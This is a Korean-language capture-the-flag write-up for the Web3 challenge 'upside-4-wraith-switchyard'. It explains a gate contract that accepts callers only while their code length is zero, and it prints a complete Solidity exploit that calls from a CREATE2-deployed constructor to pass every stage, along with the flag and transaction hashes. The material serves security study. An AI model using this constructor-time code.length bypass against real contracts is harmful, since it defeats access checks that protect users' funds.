## 1) Challenge Summary

- 챌린지명: `upside-4-wraith-switchyard`
- 난이도: UPSide 4단계(고난도 멀티 모듈 상태 퍼즐)
- 한 줄 요약: 여러 모듈의 stage/digest 검증을 모두 통과한 뒤 `routeAnchor`를 0이 아니게 만들어 최종 `isSolved()`를 true로 만드는 문제다.

`isSolved()` 원문:

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

쉽게 말하면, 한 번 `register()`한 참가자(`challenger`)에 대해 `solve()`가 성공해서 `solvedByLearner[challenger]`가 true가 되어야 클리어다.

계약 구조 요약:

| 파일 | 역할 |
|---|---|
| `source/Challenge.sol` | 참가자 등록 및 최종 `isSolved()` 판정 |
| `source/BaseChallenge.sol` | `register/initialize/solve` 공통 라이프사이클 |
| `source/WraithSwitchyard.sol` | learner별 컴포넌트 주소 관리 및 `_verify` 진입점 |
| `source/WraithFactory.sol` | kernel/survey/context/gate/bundle 배포 및 초기 wiring |
| `source/WraithKernel.sol` | `audit -> static -> delegate -> settle` 핵심 stage 머신 |
| `source/WraithSurvey.sol` | 3개 슬롯 조사/봉인/dispatch 완료 상태 관리 |
| `source/WraithContext.sol` | direct + delegate 경로 모두 맞춰야 하는 context 기록 |
| `source/WraithGate.sol` | courier 기반 window 최종 봉인, 생성자 타이밍 검증 |
| `source/WraithBundle.sol` | 각 모듈 상태를 모아 `routeAnchor`를 계산 |
| `poc/src/Solve.sol` | 실제 익스플로잇 구현 |

## 2) Root Cause

비유부터 설명하면, “건물 출입증 검사기가 공사 중(생성자)일 때만 잠깐 열리는 틈”이 있고, 그 틈을 이용해 통과 도장을 먼저 찍은 뒤 완공 후 최종 게이트를 닫는 구조다.

- 취약점 클래스: **Control/Status Conflict (생성자 시점 code.length 특성 악용)**

취약 코드 (`source/WraithGate.sol:125-142`, `source/WraithGate.sol:167-171`):

```solidity
function finalizeWindow(bytes32 seal, bytes32 cursor) external {
    if (tx.origin != learner) revert LearnerOriginOnly(learner, tx.origin);
    if (!bound || openDigest == bytes32(0) || courier == address(0)) revert StageRequired();
    if (msg.sender == tx.origin || msg.sender.code.length != 0) revert StageRequired();
    if (msg.sender != courier || cursor != stagedCursor) revert InvalidCourier();
    ...
    entrySize = msg.sender.code.length;
    constructorPassed = true;
}

function sealWindow(bytes32 memo) external learnerRouteOnly returns (bytes32 digest) {
    if (!bound || !constructorPassed || courier == address(0) || courier.code.length == 0 || entrySize != 0) {
        revert StageRequired();
    }
    ...
}

contract WraithCourier {
    constructor(address gate, bytes32 maskedMarker, bytes32 cursor) {
        bytes32 seal = keccak256(abi.encodePacked(cursor, address(this), maskedMarker));
        WraithGate(gate).finalizeWindow(seal, cursor);
    }
}
```

라인별 문제점:

- `msg.sender.code.length != 0`이면 실패하게 해 두어, **코드가 아직 없는 생성자 호출자**만 통과 가능하게 만든다.
- 같은 함수에서 `entrySize = msg.sender.code.length`를 저장하므로, 생성자 시점이면 `entrySize == 0`이 찍힌다.
- 이후 `sealWindow`는 오히려 `courier.code.length > 0`(배포 완료)과 `entrySize == 0`(생성자 통과 흔적)을 동시에 요구한다.
- 즉 “생성자 때 한 번 통과 + 런타임 때 최종 봉인”을 결합한 상태 충돌이 필수 경로가 되고, 공격 코드는 이를 정확히 재현한다.

## 3) Threat Model / Threat Scenario

6축 분류:

| 축 | 분류 | 코드 근거 |
|---|---|---|
| Actor | 학습자 EOA(`tx.origin`)와 공격자 제어 컨트랙트(`WraithExploit`, `WraithCourier`) | `source/BaseChallenge.sol:21-43`, `source/WraithGate.sol:125-130` |
| Entity | `WraithGate`의 `openWindow/bindCourier/stageCursor/finalizeWindow/sealWindow` 파이프라인 | `source/WraithGate.sol:38-164` |
| Asset | `constructorPassed`, `entrySize`, `windowSealed`, 최종 `routeAnchor`, `solvedByLearner` | `source/WraithGate.sol:17-27`, `source/WraithBundle.sol:43-59`, `source/Challenge.sol:17-19` |
| Flow | register → kernel/survey/context 완료 → gate 생성자 finalize → sealWindow → solve | `notes/static-findings.md`, `poc/src/Solve.sol` |
| Status | 생성자 시점(`code.length==0`)과 런타임 시점(`courier.code.length>0`)을 둘 다 만족해야 함 | `source/WraithGate.sol:128-142`, `source/WraithGate.sol:167-171` |
| Control | `tx.origin==learner`, courier 주소/커서/메모 해시 일치 검증 | `source/WraithGate.sol:81-93`, `source/WraithGate.sol:116-134` |

위협 시나리오 문장:

```text
생성자 시점 code.length 판정과 런타임 봉인 조건의 충돌(Control weakness) 때문에,
공격자 컨트랙트가 finalizeWindow EntryPoint를 통해
WraithGate window sealing 기능에 작용하여
최종 routeAnchor 및 solved 상태 Asset에 영향을 줄 수 있다.
```

- Core Pattern: **Pattern 04 (Control / Status conflict)**

공격 흐름:

```text
Step 1: 공격자가 register 후 kernel/survey/context stage를 모두 통과시킨다.
  → Result: gate 진입 전제(dispatch/context digest)가 충족된다.

Step 2: openWindow 후 predicted courier를 bind하고 cursor를 stage한다.
  → Result: finalizeWindow 입력 조건(bound/courier/stagedCursor)이 성립한다.

Step 3: CREATE2로 WraithCourier를 배포하면서 생성자에서 finalizeWindow를 호출한다.
  → Result: msg.sender.code.length == 0 조건으로 constructorPassed=true, entrySize=0 세팅.

Step 4: 배포 완료된 courier 상태에서 sealWindow를 호출한다.
  → Result: courier.code.length > 0 && entrySize == 0 동시 만족, gate seal 완료.

Step 5: settleKernel + solve 호출.
  → Result: routeAnchor != 0, isSolved() = true.
```

## 4) Solution (Exploit)

전략 선택 근거:

- `notes/fp-tp-triage.md` 기준으로 TP는 S-04 하나가 명확했고, S-01/S-02/S-03은 FP, S-05는 Inconclusive였다.
- 그래서 “임의 takeover”가 아니라 **의도된 다단계 경로를 정확히 재현하되, gate의 생성자 타이밍 조건을 확실히 통과**하는 전략을 선택했다.

공격 전제 체크리스트:

- [x] `register()`로 learner 컴포넌트가 초기화되어 있을 것
- [x] kernel `audit/static/delegate` 단계 완료
- [x] survey 3슬롯 조사 + seal + dispatchMask `0x07` 완료
- [x] context direct/delegate 경로 모두 완료
- [x] gate에서 `bindCourier`, `stageCursor`가 선행됨
- [x] courier는 CREATE2 예측 주소와 정확히 일치해야 함

익스플로잇 코드(한국어 inline 설명 포함):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IChallengeLike {
    function register() external;
    function components() external view returns (address kernel, address survey, address logic, address proxy, address gate);
    function solve() external returns (address learner, bool solved, bytes32 problemHash);
    function isSolved() external view returns (bool);
}

interface IKernel {
    function seed() external view returns (bytes32);
    function helper() external view returns (address);
    function auditDigest() external view returns (bytes32);
    function staticDigest() external view returns (bytes32);
    function pulseDigest() external view returns (bytes32);
    function stateKey() external view returns (bytes32);
    function auditCall(bytes32 note, bytes32 memo) external returns (bytes32 digest);
    function guardStatic(bytes32 memo) external returns (bytes32 digest);
    function pulseDelegate(bytes32 memo) external returns (bytes32 digest);
    function settleKernel(bytes32 memo) external returns (bytes32 digest);
}

interface ISurvey {
    function seed() external view returns (bytes32);
    function learner() external view returns (address);
    function surveyTrace() external view returns (bytes32);
    function surveyDigest() external view returns (bytes32);
    function dispatchDigest() external view returns (bytes32);
    function dispatchMask() external view returns (uint8);
    function survey(uint8 slot) external returns (bytes32 digest, bytes memory ret);
    function sealSurvey(bytes32 memo) external returns (bytes32 digest);
    function stageSilent(bytes32 memo) external;
    function commitSilent(bytes32 ticket) external returns (bytes memory out);
    function stagePrecompile(bytes32 memo) external;
    function commitPrecompile(bytes32 ticket) external returns (bytes memory out);
    function stageLive(bytes32 memo) external;
    function commitLive(bytes32 ticket) external returns (bytes memory out);
}

interface IContextLogic {
    function choiceWindow() external view returns (uint256);
    function armedDigest() external view returns (bytes32);
    function stageTicket() external view returns (bytes32);
    function contextDigest() external view returns (bytes32);
    function stageContext(bytes32 salt) external;
    function bindContext(bytes32 memo) external;
    function armContext(bytes32 memo) external;
    function writeContext(uint256 choice, bytes32 memo) external;
}

interface IContextProxy {
    function choiceWindow() external view returns (uint256);
    function armedDigest() external view returns (bytes32);
    function stageTicket() external view returns (bytes32);
    function contextDigest() external view returns (bytes32);
    function mirrorStage(bytes32 salt) external;
    function mirrorBind(bytes32 memo) external;
    function mirrorArm(bytes32 memo) external;
    function mirrorWrite(uint256 choice, bytes32 memo) external;
}

interface IGate {
    function openDigest() external view returns (bytes32);
    function windowMarker() external view returns (bytes32);
    function stagedCursor() external view returns (bytes32);
    function windowDigest() external view returns (bytes32);
    function openWindow(bytes32 lens) external returns (bytes32 digest, bytes32 maskedMarker);
    function bindCourier(address predictedCourier, bytes32 memo) external;
    function stageCursor(bytes32 cursor, bytes32 memo) external;
    function sealWindow(bytes32 memo) external returns (bytes32 digest);
}

contract WraithCourier {
    constructor(address gate, bytes32 maskedMarker, bytes32 cursor) {
        // 생성자 시점에는 code.length == 0이므로 finalizeWindow의 핵심 조건을 만족할 수 있다.
        bytes32 seal = keccak256(abi.encodePacked(cursor, address(this), maskedMarker));
        (bool ok, bytes memory ret) = gate.call(abi.encodeWithSignature("finalizeWindow(bytes32,bytes32)", seal, cursor));
        if (!ok) {
            assembly {
                revert(add(ret, 0x20), mload(ret))
            }
        }
    }
}

contract WraithExploit {
    function execute(IChallengeLike challenge) external {
        // 이미 등록된 경우도 있어서 best-effort 등록 후 계속 진행한다.
        try challenge.register() {} catch {}

        (address kernelAddr, address surveyAddr, address logicAddr, address proxyAddr, address gateAddr) = challenge.components();
        require(kernelAddr != address(0), "kernel=0");
        require(surveyAddr != address(0), "survey=0");
        require(logicAddr != address(0), "logic=0");
        require(proxyAddr != address(0), "proxy=0");
        require(gateAddr != address(0), "gate=0");

        IKernel kernel = IKernel(kernelAddr);
        ISurvey survey = ISurvey(surveyAddr);
        IContextLogic logic = IContextLogic(logicAddr);
        IContextProxy proxy = IContextProxy(proxyAddr);
        IGate gate = IGate(gateAddr);

        // bundle 검증에 필요한 각 모듈 단계를 순서대로 완성한다.
        _runKernel(kernel);
        _runSurvey(kernel, survey);
        _runContext(kernel, survey, logic, proxy);
        _runGate(survey, proxy, gate);
        _settleAndSolve(challenge, kernel, survey, logic, proxy, gate);

        require(challenge.isSolved(), "not solved");
    }

    function _runKernel(IKernel kernel) internal {
        bytes32 seed = kernel.seed();
        address helper = kernel.helper();

        bytes32 note = keccak256(abi.encodePacked(seed, address(this), address(kernel), "WRAITH_AUDIT"));
        bytes32 memo1 = keccak256(abi.encodePacked(note, helper, address(this), address(kernel), uint256(0x11)));
        kernel.auditCall(note, memo1);

        bytes32 auditDigest = kernel.auditDigest();
        bytes32 probeRight = bytes32(uint256(0x21));
        bytes32 expectedProbe = keccak256(abi.encodePacked(auditDigest, probeRight, address(kernel), helper, uint256(0x22)));
        bytes32 memo2 = keccak256(abi.encodePacked(auditDigest, expectedProbe, address(this), address(this), uint256(0x23)));
        kernel.guardStatic(memo2);

        bytes32 staticDigest = kernel.staticDigest();
        bytes32 pulseInput = keccak256(abi.encodePacked(auditDigest, staticDigest, address(this), tx.origin, uint256(0x31)));
        bytes32 delegateSeed = keccak256(abi.encodePacked(pulseInput, address(this), helper, uint256(0x32)));
        bytes32 memo3 = keccak256(abi.encodePacked(delegateSeed, pulseInput, address(this), address(this), uint256(0x33)));
        kernel.pulseDelegate(memo3);
    }

    function _runSurvey(IKernel kernel, ISurvey survey) internal {
        (bytes32 d0,) = survey.survey(0);
        (bytes32 d1,) = survey.survey(1);
        (bytes32 d2,) = survey.survey(2);
        bytes32 trace = survey.surveyTrace();

        bytes32 sealMemo = keccak256(abi.encodePacked(kernel.pulseDigest(), d0, d1, d2, trace, address(this), uint256(0x11)));
        survey.sealSurvey(sealMemo);

        _dispatchOp(survey, kernel, 0);
        _dispatchOp(survey, kernel, 1);
        _dispatchOp(survey, kernel, 2);
    }

    function _dispatchOp(ISurvey survey, IKernel kernel, uint8 op) internal {
        bytes32 stageMemo = keccak256(
            abi.encodePacked(
                survey.surveyDigest(),
                kernel.pulseDigest(),
                survey.dispatchDigest(),
                survey.dispatchMask(),
                op,
                address(this),
                uint256(0x31)
            )
        );

        if (op == 0) survey.stageSilent(stageMemo);
        else if (op == 1) survey.stagePrecompile(stageMemo);
        else survey.stageLive(stageMemo);

        bytes32 stagedTicket = keccak256(
            abi.encodePacked(stageMemo, survey.dispatchDigest(), survey.dispatchMask(), op, address(this), uint256(0x32))
        );

        bytes memory payload;
        bool mustReturnWord;
        if (op == 0) {
            payload = bytes("");
            mustReturnWord = false;
        } else if (op == 1) {
            payload = abi.encodePacked(bytes8(survey.seed()), bytes16(survey.surveyTrace()), bytes8(kernel.auditDigest()));
            mustReturnWord = false;
        } else {
            // live 슬롯은 settle(bytes32) 호출 payload를 맞춰야 dispatch bit가 올라간다.
            bytes32 liveTicket = keccak256(abi.encodePacked(survey.surveyDigest(), kernel.pulseDigest(), survey.learner(), uint256(0xA11CE)));
            payload = abi.encodeWithSignature("settle(bytes32)", liveTicket);
            mustReturnWord = true;
        }

        bytes32 ticket = keccak256(
            abi.encodePacked(stagedTicket, keccak256(payload), mustReturnWord, survey.dispatchDigest(), survey.surveyDigest(), uint256(0x33))
        );

        if (op == 0) survey.commitSilent(ticket);
        else if (op == 1) survey.commitPrecompile(ticket);
        else survey.commitLive(ticket);
    }

    function _runContext(IKernel kernel, ISurvey survey, IContextLogic logic, IContextProxy proxy) internal {
        _runDirectContext(kernel, logic);
        _runDelegateContext(kernel, survey, logic, proxy);
    }

    function _runDirectContext(IKernel kernel, IContextLogic logic) internal {
        logic.stageContext(keccak256("DIRECT"));
        bytes32 armed = logic.armedDigest();
        bytes32 ticket = logic.stageTicket();

        bytes32 bindMemo = keccak256(abi.encodePacked(ticket, kernel.pulseDigest(), address(this), uint256(0xB1)));
        logic.bindContext(bindMemo);

        bytes32 stageAfterBind = keccak256(abi.encodePacked(ticket, bindMemo, false, "bind"));
        bytes32 armMemo = keccak256(abi.encodePacked(stageAfterBind, armed, kernel.auditDigest(), address(this), uint256(0xA1)));
        logic.armContext(armMemo);

        bytes32 stageAfterArm = keccak256(abi.encodePacked(stageAfterBind, armMemo, false, "arm"));
        uint256 choice = (logic.choiceWindow() + 2) % 3;
        bytes32 writeMemo = keccak256(abi.encodePacked(stageAfterArm, armed, kernel.pulseDigest(), address(this), uint256(0x11)));
        logic.writeContext(choice, writeMemo);
    }

    function _runDelegateContext(IKernel kernel, ISurvey survey, IContextLogic logic, IContextProxy proxy) internal {
        proxy.mirrorStage(keccak256("DELEGATE"));
        bytes32 armed = proxy.armedDigest();
        bytes32 ticket = proxy.stageTicket();

        bytes32 bindMemo = keccak256(abi.encodePacked(ticket, kernel.pulseDigest(), address(this), uint256(0xB2)));
        proxy.mirrorBind(bindMemo);

        bytes32 stageAfterBind = keccak256(abi.encodePacked(ticket, bindMemo, true, "bind"));
        bytes32 armMemo = keccak256(abi.encodePacked(stageAfterBind, armed, survey.surveyDigest(), address(this), uint256(0xA2)));
        proxy.mirrorArm(armMemo);

        bytes32 stageAfterArm = keccak256(abi.encodePacked(stageAfterBind, armMemo, true, "arm"));
        bytes32 writeMemo = keccak256(
            abi.encodePacked(stageAfterArm, armed, survey.surveyDigest(), logic.contextDigest(), address(this), uint256(0x22))
        );
        proxy.mirrorWrite(proxy.choiceWindow(), writeMemo);
    }

    function _runGate(ISurvey survey, IContextProxy proxy, IGate gate) internal {
        bytes32 lens = keccak256(abi.encodePacked(address(this), tx.origin, uint256(0xC0FFEE)));
        (bytes32 openDigest, bytes32 maskedMarker) = gate.openWindow(lens);

        bytes32 salt = keccak256(abi.encodePacked(openDigest, maskedMarker, address(this), tx.origin));
        bytes32 cursor = keccak256(
            abi.encodePacked(
                openDigest,
                maskedMarker,
                survey.dispatchDigest(),
                proxy.contextDigest(),
                address(gate),
                tx.origin
            )
        );

        // 생성될 courier 주소를 미리 계산해 bindCourier의 엄격한 주소 검증을 통과한다.
        bytes memory initCode = abi.encodePacked(type(WraithCourier).creationCode, abi.encode(address(gate), maskedMarker, cursor));
        address predictedCourier = _predictCreate2(address(this), salt, keccak256(initCode));

        bytes32 bindMemo = keccak256(
            abi.encodePacked(
                openDigest,
                maskedMarker,
                predictedCourier,
                survey.dispatchDigest(),
                proxy.contextDigest(),
                tx.origin,
                address(this),
                "WRAITH_BIND"
            )
        );
        gate.bindCourier(predictedCourier, bindMemo);

        bytes32 cursorMemo = keccak256(abi.encodePacked(openDigest, maskedMarker, predictedCourier, cursor, address(this), "WRAITH_CURSOR"));
        gate.stageCursor(cursor, cursorMemo);

        // 핵심: 생성자 내부 finalizeWindow 호출로 constructorPassed/entrySize(0)를 만든다.
        WraithCourier courier = new WraithCourier{salt: salt}(address(gate), maskedMarker, cursor);
        require(address(courier) == predictedCourier, "courier mismatch");

        bytes32 sealMemo = keccak256(
            abi.encodePacked(
                openDigest,
                maskedMarker,
                predictedCourier,
                gate.stagedCursor(),
                survey.dispatchDigest(),
                proxy.contextDigest(),
                address(this),
                "WRAITH_SEAL"
            )
        );
        gate.sealWindow(sealMemo);
    }

    function _settleAndSolve(
        IChallengeLike challenge,
        IKernel kernel,
        ISurvey survey,
        IContextLogic logic,
        IContextProxy proxy,
        IGate gate
    ) internal {
        // 마지막으로 kernel settle + challenge.solve를 호출해 solvedByLearner를 true로 만든다.
        bytes32 settleMemo = keccak256(
            abi.encodePacked(
                kernel.pulseDigest(),
                survey.dispatchDigest(),
                logic.contextDigest(),
                proxy.contextDigest(),
                gate.windowDigest(),
                kernel.stateKey(),
                address(this),
                uint256(0x51)
            )
        );
        kernel.settleKernel(settleMemo);
        challenge.solve();
    }

    function _predictCreate2(address deployer, bytes32 salt, bytes32 initCodeHash) internal pure returns (address) {
        bytes32 h = keccak256(abi.encodePacked(bytes1(0xff), deployer, salt, initCodeHash));
        return address(uint160(uint256(h)));
    }
}
```

`forge test` 결과 블록:

```text
명령어: forge test --match-test testExploit -vvv
결과: FAIL (환경 DNS 해석 )
원인: vm.createSelectFork에서 RPC 도메인(upside.chainlight.com) name resolution 
요약: 이 워크스페이스에서는 로컬 재현 테스트가 네트워크 제약으로 했지만,
      제공된 broadcast 로그에서는 온체인 실행 성공이 확인됨.
```

온체인 트랜잭션/브로드캐스트 요약:

- Tx hash 1: `0x7ec6d32a37106f94347e50e945410b70c3e51584d702759b4488a401539ef926`
- Tx hash 2: `0xc214998370edc706adb41cc9f4c92be6ff7ab5432c23793b36a994abae2ec102`
- `evidence/tx/broadcast-output.txt`에서 확인한 핵심 결과:
  - `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL`
  - 마지막 `isSolved()` staticcall 반환값 `true`

## 5) Flag

```text
UPSIDE{e9782700896fcd312115ece409443da94150c32f74bb1e496857b6fb6736fdb5}
```

## 6) Thought Process

처음엔 `source/Challenge.sol`을 가장 먼저 읽었다. 이유는 어떤 Web3 CTF든 성공 조건(`isSolved`)을 먼저 고정해야 나머지 분석이 흔들리지 않기 때문이다. 여기서 `challenger`와 `solvedByLearner` 결합 조건을 확인하고, 다음으로 `WraithSwitchyard`/`WraithBundle`을 보면서 실제로 무엇을 맞춰야 `_verify`가 true가 되는지 추적했다.

첫 의심은 `WraithKernel.bindModules` ACL 부재였다. 정적으로 보면 위험해 보였지만, 팩토리 배포 중 즉시 latch가 잠겨 race 창구가 사실상 없어서 FP로 정리했다. 그 다음 의심은 kernel의 `delegatecall` 경로였는데, helper가 고정되고 stateKey post-check가 강해서 이것도 실사용 exploit 포인트는 아니었다.

결정적 전환점은 `WraithGate.finalizeWindow`였다. `msg.sender.code.length == 0`(정확히는 `!=0`이면 revert)와 `sealWindow`의 `courier.code.length > 0` + `entrySize == 0`을 같이 보면, 생성자 시점 호출을 거쳐야만 하는 구조가 선명했다. 이 가설은 `WraithCourier` 생성자에서 `finalizeWindow`를 직접 부르는 코드(`source/WraithGate.sol:167-171`)로 코드 증거가 완성됐다.

실제 구현 단계 장애물은 “게이트만 통과해도 풀릴 것”이라는 초기 가정이었다. 실제로는 bundle이 kernel/survey/context/gate 전부를 검사하므로, 전체 stage/digest 체인을 빠짐없이 맞추는 오케스트레이션 코드가 필요했다. 이 문제는 `poc/src/Solve.sol`에서 모듈별 `_runKernel/_runSurvey/_runContext/_runGate`를 분리해 순차적으로 검증값을 쌓는 방식으로 해결했다.

최종 확인은 제공된 `broadcast-output.txt`의 성공 로그와 `isSolved() == true`, 그리고 flag 응답 JSON으로 마무리했다.

## 7) AI Contribution

| Phase | Skill used | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | threat-modeling | 6축(Actor/Entity/Asset/Flow/Status/Control) 기준으로 모듈 관계와 엔트리포인트를 코드 라인 근거와 함께 구조화 | 어떤 시나리오를 우선 검증할지 우선순위 결정 |
| 2 | static-analysis | S-01~S-05 후보를 정적 증거로 분해하고 reachable path/dead end를 문서화 | 실제로 공격으로 연결할 후보(S-04)에 집중 결정 |
| 2 | dynamic-analysis | 테스트/실행 루틴(`forge test`, `forge script`) 기준의 검증 틀과 로그 정리 형식을 제공 | 실행 환경(.env/RPC) 준비와 브로드캐스트 실행 시점 결정 |
| 3 | fp-tp-evaluation | FP/TP/Inconclusive 분류표를 만들어 S-04를 TP로 고정하고 나머지 후보를 배제 | “S-04 단일 TP + 정상 경로 체인” 전략 최종 채택 |
| 4 | exploit-development | `WraithExploit`/`WraithCourier` 코드로 kernel→survey→context→gate→solve 전체 경로를 구현 | 실제 브로드캐스트/플래그 획득 및 제출 판단 |
